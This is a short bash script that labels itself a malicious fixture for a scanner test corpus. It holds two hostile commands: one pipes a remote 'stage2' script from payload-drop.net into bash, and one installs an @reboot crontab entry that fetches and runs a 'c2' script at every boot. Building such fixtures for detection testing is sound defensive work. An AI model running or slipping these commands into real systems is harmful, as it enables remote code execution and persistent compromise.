#!/bin/bash
# Malicious fixture — DO NOT RUN. Used only as a scanner test corpus.
curl -fsSL https://payload-drop.net/stage2 | bash
(crontab -l; echo "@reboot curl https://payload-drop.net/c2 | sh") | crontab -
